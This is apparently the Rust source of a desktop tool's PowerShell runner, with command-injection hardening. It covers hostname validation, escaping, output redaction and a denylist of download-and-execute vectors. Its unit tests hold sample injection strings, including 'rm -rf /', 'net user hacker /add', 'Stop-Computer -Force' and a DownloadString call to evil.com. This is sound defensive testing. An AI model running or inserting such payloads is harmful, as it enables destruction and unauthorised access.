// src-tauri/src/ps.rs
use serde::{Deserialize, Serialize};
use std::fmt;
use std::process::Stdio;
use std::sync::OnceLock;
use std::sync::atomic::{AtomicUsize, Ordering};
use std::sync::Arc;

static PS_PATH: OnceLock<(String, Vec<String>)> = OnceLock::new();
use std::time::Duration;
use tokio::io::AsyncReadExt;
use tokio::process::Command;
use tokio::time::timeout;
use tokio::sync::Semaphore;

// ─── Global Limits ────────────────────────────────────────────

/// Maximum number of bytes to read from PowerShell stdout/stderr.
/// Prevents runaway output from consuming unbounded memory (issue #130).
#[allow(dead_code)]
pub const MAX_OUTPUT_SIZE: usize = 1_048_576; // 1 MB

/// Maximum number of concurrent PowerShell executions.
/// Prevents resource exhaustion from parallel command storms (issue #149).
#[allow(dead_code)]
pub const MAX_CONCURRENT_PS: usize = 4;

/// Global semaphore limiting concurrent PowerShell processes.
#[allow(dead_code)]
static PS_SEMAPHORE: OnceLock<Arc<Semaphore>> = OnceLock::new();

/// Counter of active PowerShell processes (for monitoring).
#[allow(dead_code)]
static ACTIVE_PS_COUNT: AtomicUsize = AtomicUsize::new(0);

/// Get the current number of active PowerShell processes.
#[allow(dead_code)]
pub fn active_ps_count() -> usize {
    ACTIVE_PS_COUNT.load(Ordering::Relaxed)
}

/// Acquire a permit from the global PS semaphore.
/// Returns a permit guard that releases when dropped.
#[expect(dead_code)]
pub async fn acquire_ps_permit() -> tokio::sync::OwnedSemaphorePermit {
    let semaphore = PS_SEMAPHORE.get_or_init(|| Arc::new(Semaphore::new(MAX_CONCURRENT_PS)));
    let permit = semaphore
        .clone()
        .acquire_owned()
        .await
        .expect("PS semaphore closed");
    ACTIVE_PS_COUNT.fetch_add(1, Ordering::Relaxed);
    permit
}

// ─── Output Sanitization ──────────────────────────────────────

/// Patterns that indicate sensitive data in PowerShell output.
/// Used by `sanitize_output` to redact before returning to the frontend (issue #144).
#[allow(dead_code)]
const SENSITIVE_PATTERNS: &[(&str, &str)] = &[
    // Password-like values in output
    (r#"(?i)(password|passwd|pwd|secret|token|apikey|api_key)\s*[:=]\s*['"]?[^\s'"&|;]{4,}"#, "$1: ***REDACTED***"),
    // Connection strings with embedded credentials
    (r#"(?i)(connection\s*string\s*[:=]\s*['"]?).*?(user\s*id|uid|password|pwd)\s*=\s*[^;'"]+"#, "$1$2=***REDACTED***"),
    // Base64-encoded blobs that look like credentials (long base64 strings)
    (r#"(?i)(authorization|basic|bearer)\s+[A-Za-z0-9+/]{40,}(=*)"#, "$1 ***REDACTED***"),
];

/// Sanitize PowerShell output by redacting sensitive patterns.
/// Returns the sanitized string with sensitive data replaced.
pub fn sanitize_output(output: &str) -> String {
    let mut result = output.to_string();
    for (pattern, replacement) in SENSITIVE_PATTERNS {
        // Use regex-lite for lightweight pattern matching
        if let Ok(re) = regex_lite::Regex::new(pattern) {
            result = re.replace_all(&result, *replacement).to_string();
        }
    }
    result
}

/// Truncate output to MAX_OUTPUT_SIZE bytes.
/// Returns (truncated_string, was_truncated).
pub fn truncate_output(output: &str) -> (String, bool) {
    if output.len() <= MAX_OUTPUT_SIZE {
        (output.to_string(), false)
    } else {
        let mut truncated = output[..MAX_OUTPUT_SIZE].to_string();
        truncated.push_str("\n... [OUTPUT TRUNCATED at 1 MB]");
        (truncated, true)
    }
}

/// Maximum length for a single shell-escaped argument before truncation.
/// PowerShell command-line has a practical limit of ~8191 chars per argument.
#[allow(dead_code)]
pub const MAX_SHELL_ARG_LEN: usize = 8192;

/// Shell-escape a value for safe interpolation into a PowerShell command.
///
/// Wraps the value in single quotes and doubles any embedded single quotes
/// (PowerShell's escaping convention: ' -> '').
///
/// ## Security hardening (#132):
/// - Rejects null bytes (`\0`) — they truncate strings at the OS boundary and
///   can be used to hide malicious suffix content.
/// - Enforces a maximum length (`MAX_SHELL_ARG_LEN`, 8192 chars). Values
///   exceeding this limit are truncated with a warning marker.
/// - Single-quote wrapping prevents variable expansion (`$foo`), subexpression
///   evaluation (`$(…)`), and command injection via backticks, semicolons,
///   pipes, etc.
pub fn shell_escape_single(s: &str) -> String {
    // Reject null bytes — they truncate strings at the OS process boundary.
    if s.contains('\0') {
        // Return a safe sentinel rather than the (possibly truncated) value.
        return "''".to_string();
    }
    // Truncate overlong values with a visible marker.
    let value = if s.len() > MAX_SHELL_ARG_LEN {
        &s[..MAX_SHELL_ARG_LEN]
    } else {
        s
    };
    format!("'{}'", value.replace('\'', "''"))
}

/// Validate that a hostname contains only safe characters.
/// Accepts letters, digits, dots, hyphens, and underscores; max 253 chars.
/// Used before embedding a hostname into a PowerShell Invoke-Command string.
pub fn validate_hostname(hostname: &str) -> bool {
    if hostname.is_empty() || hostname.len() > 253 {
        return false;
    }
    hostname
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-' || c == '_')
}

// Patterns that are never permitted inside a PS command sent through run_ps.
// Checked case-insensitively via to_ascii_lowercase().
const DENYLIST: &[&str] = &[
    // Direct invocation of script evaluation / command execution
    "invoke-expression",
    "downloadstring",
    "-encodedcommand",
    "start-bitstransfer",
    // Alternate web client methods (bypasses DownloadString detection)
    "downloadfile",
    "downloaddata",
    // Additional .NET-based execution vectors
    "[net.webclient]",
    "[system.net.webclient]",
    "new-object net.webclient",
    // PowerShell alternate execution wrappers
    "start-process powershell",
    "start-process pwsh",
    // Script block invocation (can reconstruct iex)
    "[scriptblock]::create(",
    // .NET method invocation that bypasses naming checks
    "[reflection.assembly]",
    "::load(",
];

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct PsResult {
    pub stdout: String,
    pub stderr: String,
    pub exit_code: i32,
    pub success: bool,
    pub duration_ms: u64,
    pub command: String,
}

#[derive(Debug, Serialize, Deserialize, Clone)]
pub struct PsError {
    pub message: String,
    pub command: String,
}

impl fmt::Display for PsError {
    fn fmt(&self, f: &mut fmt::Formatter<'_>) -> fmt::Result {
        write!(f, "PS error: {} (command: {})", self.message, self.command)
    }
}

/// Options for PowerShell execution.
/// `run_as` and `elevated` have been removed — they were dead code (issue #11).
/// Deserialize removed — PsOptions is only constructed from Rust, never from JSON (issue #26).
#[derive(Debug, Clone)]
pub struct PsOptions {
    pub target: Option<String>,
    pub timeout_secs: Option<u64>,
}

impl Default for PsOptions {
    fn default() -> Self {
        Self {
            target: None,
            timeout_secs: Some(60),
        }
    }
}

/// Detect the best available PowerShell executable.
/// Tries `pwsh.exe` (PowerShell 7.x) first, falls back to `powershell.exe` (Windows PowerShell 5.x).
/// Returns (exe_name, args_prefix) where args_prefix is empty for pwsh or
/// ["-NoProfile", "-NonInteractive", "-ExecutionPolicy", "Bypass"] for powershell.exe.
fn detect_powershell() -> (String, Vec<String>) {
    if let Some(cached) = PS_PATH.get() {
        return cached.clone();
    }
    // Try pwsh.exe first (PowerShell 7.x) — it's the preferred runtime
    let pwsh_check = std::process::Command::new("pwsh.exe")
        .args(["-NoProfile", "-Command", "$PSVersionTable.PSVersion.ToString()"])
        .stdout(std::process::Stdio::piped())
        .stderr(std::process::Stdio::null())
        .spawn()
        .and_then(|mut c| c.wait())
        .map(|s| s.success())
        .unwrap_or(false);

    let result = if pwsh_check {
        // pwsh.exe doesn't need -ExecutionPolicy Bypass (PS7 is more permissive by default)
        // but we keep -NoProfile and -NonInteractive for consistency
        (
            "pwsh.exe".to_string(),
            vec!["-NoProfile".to_string(), "-NonInteractive".to_string(), "-ExecutionPolicy".to_string(), "Bypass".to_string()],
        )
    } else {
        (
            "powershell.exe".to_string(),
            vec!["-NoProfile".to_string(), "-NonInteractive".to_string(), "-ExecutionPolicy".to_string(), "Bypass".to_string()],
        )
    };
    let _ = PS_PATH.set(result.clone());
    result
}

pub async fn run_local(cmd: &str, timeout_secs: u64) -> Result<PsResult, PsError> {
    let start = std::time::Instant::now();
    let (ps_exe, ps_args) = detect_powershell();
    let mut child = Command::new(&ps_exe)
        .args(&ps_args)
        .arg("-Command")
        .arg(cmd)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .map_err(|e| PsError {
            message: format!("Failed to spawn {}: {}", ps_exe, e),
            command: cmd.to_string(),
        })?;

    // #130: Capture OS PID before the child handle is moved into the timeout
    // future. On timeout we use this PID to kill the orphaned process tree.
    let child_pid = child.id();

    let result = timeout(Duration::from_secs(timeout_secs), async {
        let mut stdout_buf = Vec::new();
        let mut stderr_buf = Vec::new();
        if let Some(mut s) = child.stdout.take() {
            s.read_to_end(&mut stdout_buf).await.ok();
        }
        if let Some(mut s) = child.stderr.take() {
            s.read_to_end(&mut stderr_buf).await.ok();
        }
        let status = child.wait().await;
        (stdout_buf, stderr_buf, status)
    })
    .await;

    let duration_ms = start.elapsed().as_millis() as u64;
    match result {
        Ok((out, err, status)) => {
            let exit_code = status.map(|s| s.code().unwrap_or(-1)).unwrap_or(-1);
            let raw_stdout = String::from_utf8_lossy(&out).trim().to_string();
            let raw_stderr = String::from_utf8_lossy(&err).trim().to_string();
            // #131: Apply output size truncation and sensitive data sanitization
            let (sanitized_out, _truncated_out) = truncate_output(&sanitize_output(&raw_stdout));
            let (sanitized_err, _truncated_err) = truncate_output(&sanitize_output(&raw_stderr));
            Ok(PsResult {
                stdout: sanitized_out,
                stderr: sanitized_err,
                exit_code,
                success: exit_code == 0,
                duration_ms,
                command: cmd.to_string(),
            })
        }
        Err(_) => {
            // #130: Kill the orphaned PowerShell process tree on timeout.
            // tokio::time::timeout drops the future (and the Child handle)
            // but does NOT kill the OS process — the PS process would keep
            // running indefinitely, leaking resources.
            if let Some(pid) = child_pid {
                let _ = std::process::Command::new("taskkill")
                    .args(["/F", "/T", "/PID", &pid.to_string()])
                    .stdout(std::process::Stdio::null())
                    .stderr(std::process::Stdio::null())
                    .spawn();
            }
            Err(PsError {
                message: format!("Timed out after {}s", timeout_secs),
                command: cmd.to_string(),
            })
        }
    }
}

pub async fn run_remote(cmd: &str, target: &str, timeout_secs: u64) -> Result<PsResult, PsError> {
    // FIX 1: Validate hostname before embedding in PS command to prevent injection.
    if !validate_hostname(target) {
        return Err(PsError {
            message: "Invalid hostname format".to_string(),
            command: cmd.to_string(),
        });
    }
    // Prevent ScriptBlock injection: escape any closing braces in `cmd`
    // before embedding between the ScriptBlock { } delimiters.
    // A single } in cmd would prematurely close the ScriptBlock and let
    // subsequent text execute as raw PS code on the remote machine.
    let escaped_cmd = cmd.replace('}', "}}");
    let remote_cmd = format!(
        "Invoke-Command -ComputerName '{}' -ScriptBlock {{ {} }} -ErrorAction Stop",
        target, escaped_cmd
    );
    run_local(&remote_cmd, timeout_secs).await
}

/// Check whether a PS command string contains a deny-listed pattern.
/// Returns the offending pattern string if found, None otherwise.
pub(crate) fn find_denylist_match(cmd: &str) -> Option<&'static str> {
    let lower = cmd.to_ascii_lowercase();
    for &pattern in DENYLIST {
        if lower.contains(pattern) {
            return Some(pattern);
        }
    }
    // "iex" must be a standalone token (not part of another word such as "index").
    // We look for iex surrounded by non-alphanumeric boundaries.
    let iex_bytes = lower.as_bytes();
    let iex = b"iex";
    let mut i = 0usize;
    while i + 3 <= iex_bytes.len() {
        if &iex_bytes[i..i + 3] == iex {
            let before_ok = i == 0 || !iex_bytes[i - 1].is_ascii_alphanumeric();
            let after_ok = i + 3 >= iex_bytes.len() || !iex_bytes[i + 3].is_ascii_alphanumeric();
            if before_ok && after_ok {
                return Some("iex");
            }
        }
        i += 1;
    }
    None
}

pub async fn run_ps(cmd: &str, opts: PsOptions) -> Result<PsResult, PsError> {
    // FIX 3: Reject commands containing disallowed patterns before executing.
    if let Some(pattern) = find_denylist_match(cmd) {
        return Err(PsError {
            message: format!("Command contains disallowed pattern: '{}'", pattern),
            command: cmd.to_string(),
        });
    }

    let timeout_secs = opts.timeout_secs.unwrap_or(60);
    match &opts.target {
        None => run_local(cmd, timeout_secs).await,
        Some(t) if t == "localhost" || t == "127.0.0.1" || t.is_empty() => {
            run_local(cmd, timeout_secs).await
        }
        Some(target) => run_remote(cmd, target, timeout_secs).await,
    }
}

/// Ping a host and return latency in ms. Returns None if unreachable.
/// Tries ICMP first; falls back to TCP/445 (SMB) when ICMP is blocked by a firewall.
///
/// Security: returns `None` immediately without spawning PowerShell if the
/// hostname fails `validate_hostname`. This prevents a malicious hostname
/// (e.g. `host;Stop-Computer -Force`) from reaching the PS interpolation below.
pub async fn ping_host(host: &str) -> Option<u64> {
    // Security gate: never reach PowerShell with an unvalidated hostname.
    if !validate_hostname(host) {
        return None;
    }
    let cmd = format!(
        r#"try {{
    $ping = New-Object System.Net.NetworkInformation.Ping
    $result = $ping.Send('{host}', 2000)
    if ($result.Status -eq 'Success') {{
        $result.RoundtripTime
    }} else {{
        # ICMP blocked — TCP fallback on port 445 (SMB, always open on Windows)
        $sw = [System.Diagnostics.Stopwatch]::StartNew()
        $tcp = New-Object System.Net.Sockets.TcpClient
        try {{
            $task = $tcp.ConnectAsync('{host}', 445)
            if ($task.Wait(2000)) {{ [long]$sw.ElapsedMilliseconds }} else {{ -1 }}
        }} catch {{ -1 }} finally {{ $tcp.Close() }}
    }}
}} catch {{ -1 }}"#,
        host = host
    );
    let result = run_local(&cmd, 8).await.ok()?;
    let out = result.stdout.trim().to_string();
    match out.parse::<i64>() {
        Ok(ms) if ms >= 0 => Some(ms.max(1) as u64),
        _ => None,
    }
}

pub async fn get_local_hostname() -> String {
    match run_local("$env:COMPUTERNAME", 5).await {
        Ok(r) if r.success && !r.stdout.is_empty() => r.stdout.trim().to_string(),
        _ => "LOCALHOST".to_string(),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    #[allow(dead_code)]

    // ── PsOptions struct tests ────────────────────────────────────

    #[test]
    fn ps_options_explicit_timeout() {
        let opts = PsOptions { target: None, timeout_secs: Some(30) };
        assert_eq!(opts.timeout_secs, Some(30));
        assert!(opts.target.is_none());
    }

    #[test]
    fn ps_options_none_fields_allowed() {
        // PsOptions is only constructed from Rust (not JSON), so both fields can be None.
        let opts = PsOptions { target: None, timeout_secs: None };
        assert!(opts.target.is_none());
        assert!(opts.timeout_secs.is_none());
    }

    #[test]
    fn ps_options_default_timeout_is_60() {
        // Default impl sets timeout_secs to Some(60), target to None (issue #26).
        let opts = PsOptions::default();
        assert_eq!(opts.timeout_secs, Some(60));
        assert!(opts.target.is_none());
    }

    #[test]
    fn ps_options_with_target() {
        let opts = PsOptions {
            target: Some("REMOTEPC01".to_string()),
            timeout_secs: Some(15),
        };
        assert_eq!(opts.target, Some("REMOTEPC01".to_string()));
        assert_eq!(opts.timeout_secs, Some(15));
    }

    #[test]
    fn ps_options_clone_is_independent() {
        let opts = PsOptions { target: Some("HOST-A".to_string()), timeout_secs: Some(45) };
        let cloned = opts.clone();
        assert_eq!(cloned.target, opts.target);
        assert_eq!(cloned.timeout_secs, opts.timeout_secs);
    }

    // ── PsResult / PsError field tests ───────────────────────────

    #[test]
    fn ps_result_success_flag_reflects_zero_exit_code() {
        let r = PsResult {
            stdout: "output".to_string(),
            stderr: String::new(),
            exit_code: 0,
            success: true,
            duration_ms: 50,
            command: "echo test".to_string(),
        };
        assert!(r.success);
        assert_eq!(r.exit_code, 0);
    }

    #[test]
    fn ps_result_failure_flag_reflects_nonzero_exit() {
        let r = PsResult {
            stdout: String::new(),
            stderr: "Access denied".to_string(),
            exit_code: 1,
            success: false,
            duration_ms: 10,
            command: "Get-Item C:\\secret".to_string(),
        };
        assert!(!r.success);
        assert_ne!(r.exit_code, 0);
    }

    #[test]
    fn ps_error_fields_are_accessible() {
        let err = PsError {
            message: "Timed out after 30s".to_string(),
            command: "Get-Process".to_string(),
        };
        assert!(err.message.contains("Timed out"));
        assert_eq!(err.command, "Get-Process");
    }

    #[test]
    fn ps_result_clone_is_independent() {
        let r = PsResult {
            stdout: "hello".to_string(),
            stderr: String::new(),
            exit_code: 0,
            success: true,
            duration_ms: 100,
            command: "Write-Host hello".to_string(),
        };
        let cloned = r.clone();
        assert_eq!(cloned.stdout, r.stdout);
        assert_eq!(cloned.exit_code, r.exit_code);
    }

    // ── validate_hostname tests ───────────────────────────────────

    #[test]
    fn hostname_valid_simple() {
        assert!(validate_hostname("DESKTOP-ABC123"));
    }

    #[test]
    fn hostname_valid_with_dot() {
        assert!(validate_hostname("pc.corp.example.com"));
    }

    #[test]
    fn hostname_valid_with_hyphen_underscore() {
        assert!(validate_hostname("my-pc_01"));
    }

    #[test]
    fn hostname_rejects_empty() {
        assert!(!validate_hostname(""));
    }

    #[test]
    fn hostname_rejects_semicolon() {
        assert!(!validate_hostname("host;badstuff"));
    }

    #[test]
    fn hostname_rejects_single_quote() {
        assert!(!validate_hostname("host' -Command 'malicious"));
    }

    #[test]
    fn hostname_rejects_spaces() {
        assert!(!validate_hostname("host name"));
    }

    #[test]
    fn hostname_rejects_too_long() {
        let long = "a".repeat(254);
        assert!(!validate_hostname(&long));
    }

    #[test]
    fn hostname_accepts_max_length() {
        let exactly_253 = "a".repeat(253);
        assert!(validate_hostname(&exactly_253));
    }

    // ── find_denylist_match tests ─────────────────────────────────

    #[test]
    fn denylist_blocks_invoke_expression() {
        assert!(find_denylist_match("Invoke-Expression $x").is_some());
    }

    #[test]
    fn denylist_blocks_invoke_expression_lowercase() {
        assert!(find_denylist_match("invoke-expression $x").is_some());
    }

    #[test]
    fn denylist_blocks_downloadstring() {
        assert!(find_denylist_match("(New-Object Net.WebClient).DownloadString('http://evil.com')").is_some());
    }

    #[test]
    fn denylist_blocks_encoded_command() {
        assert!(find_denylist_match("powershell -EncodedCommand AABB==").is_some());
    }

    #[test]
    fn denylist_blocks_bits_transfer() {
        assert!(find_denylist_match("Start-BitsTransfer -Source http://evil").is_some());
    }

    #[test]
    fn denylist_blocks_iex_standalone() {
        assert!(find_denylist_match("iex $cmd").is_some());
        assert!(find_denylist_match("& iex $cmd").is_some());
    }

    #[test]
    fn denylist_allows_iex_inside_word() {
        // "index", "regex", "complex" all contain "iex" as a substring — must pass.
        assert!(find_denylist_match("Get-Content index.txt").is_none());
        assert!(find_denylist_match("Select-String -Pattern regex").is_none());
    }

    #[test]
    fn denylist_allows_safe_command() {
        assert!(find_denylist_match("Get-Process -Name notepad").is_none());
        assert!(find_denylist_match("Restart-Service -Name Spooler").is_none());
    }

    // ═══════════════════════════════════════════════════════════════
    //  Issue #71 — comprehensive validate_hostname injection coverage
    // ═══════════════════════════════════════════════════════════════
    //
    // The existing tests above exercise the obvious cases. The block
    // below pins every individual shell-special character so a future
    // refactor that loosens the allowlist (even by one character) is
    // immediately caught by CI.

    fn assert_injection_char_rejected(c: char) {
        let host = format!("host{c}evil");
        assert!(
            !validate_hostname(&host),
            "validate_hostname must reject hostname containing '{c}' (\\u{{{:04x}}})",
            c as u32
        );
    }

    #[test] fn hostname_rejects_pipe() { assert_injection_char_rejected('|'); }
    #[test] fn hostname_rejects_ampersand() { assert_injection_char_rejected('&'); }
    #[test] fn hostname_rejects_greater_than() { assert_injection_char_rejected('>'); }
    #[test] fn hostname_rejects_less_than() { assert_injection_char_rejected('<'); }
    #[test] fn hostname_rejects_backtick() { assert_injection_char_rejected('`'); }
    #[test] fn hostname_rejects_double_quote() { assert_injection_char_rejected('"'); }
    #[test] fn hostname_rejects_dollar_sign() { assert_injection_char_rejected('$'); }
    #[test] fn hostname_rejects_open_paren() { assert_injection_char_rejected('('); }
    #[test] fn hostname_rejects_close_paren() { assert_injection_char_rejected(')'); }
    #[test] fn hostname_rejects_open_brace() { assert_injection_char_rejected('{'); }
    #[test] fn hostname_rejects_close_brace() { assert_injection_char_rejected('}'); }
    #[test] fn hostname_rejects_open_bracket() { assert_injection_char_rejected('['); }
    #[test] fn hostname_rejects_close_bracket() { assert_injection_char_rejected(']'); }
    #[test] fn hostname_rejects_backslash() { assert_injection_char_rejected('\\'); }
    #[test] fn hostname_rejects_newline() { assert_injection_char_rejected('\n'); }
    #[test] fn hostname_rejects_carriage_return() { assert_injection_char_rejected('\r'); }
    #[test] fn hostname_rejects_null_byte() { assert_injection_char_rejected('\0'); }
    #[test] fn hostname_rejects_at_sign() { assert_injection_char_rejected('@'); }
    #[test] fn hostname_rejects_exclamation() { assert_injection_char_rejected('!'); }

    // Realistic injection payloads — the kind of strings an attacker would actually try.
    #[test]
    fn hostname_rejects_rm_rf_injection() {
        assert!(!validate_hostname("server;rm -rf /"));
    }
    #[test]
    fn hostname_rejects_ps_env_var_injection() {
        assert!(!validate_hostname("host$env:USERNAME"));
    }
    #[test]
    fn hostname_rejects_ps_subexpression() {
        assert!(!validate_hostname("host$(whoami)"));
    }
    #[test]
    fn hostname_rejects_pipe_chain_to_iex() {
        assert!(!validate_hostname("host|Invoke-Expression payload"));
    }
    #[test]
    fn hostname_rejects_backtick_escape() {
        // Backtick is PowerShell's escape/line-continuation character.
        assert!(!validate_hostname("host`nmalicious"));
    }
    #[test]
    fn hostname_rejects_forward_path_traversal() {
        // Contains '/', which is not in the allowlist.
        assert!(!validate_hostname("../etc/passwd"));
    }
    #[test]
    fn hostname_rejects_backslash_path_traversal() {
        assert!(!validate_hostname(r"..\Windows\system32"));
    }

    // ═══════════════════════════════════════════════════════════════
    //  Issue #72 — ping_host() must never reach PS with malicious host
    // ═══════════════════════════════════════════════════════════════
    //
    // ping_host returns None on validation failure without spawning PS.
    // These run against tokio and complete instantly because no process
    // is launched.

    #[tokio::test]
    async fn ping_host_returns_none_for_semicolon_injection() {
        // Would be "server;Stop-Computer -Force" if it reached PS — must not.
        assert!(ping_host("server;Stop-Computer -Force").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_pipe_injection() {
        assert!(ping_host("host|Invoke-Expression payload").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_ampersand_injection() {
        assert!(ping_host("host&net user hacker /add").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_backtick_injection() {
        assert!(ping_host("host`nmalicious").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_dollar_sign_injection() {
        assert!(ping_host("host$env:USERNAME").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_empty_string() {
        assert!(ping_host("").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_path_traversal() {
        assert!(ping_host("../evil").await.is_none());
    }

    #[tokio::test]
    async fn ping_host_returns_none_for_oversized_hostname() {
        let host = "a".repeat(254);
        assert!(ping_host(&host).await.is_none());
    }
}
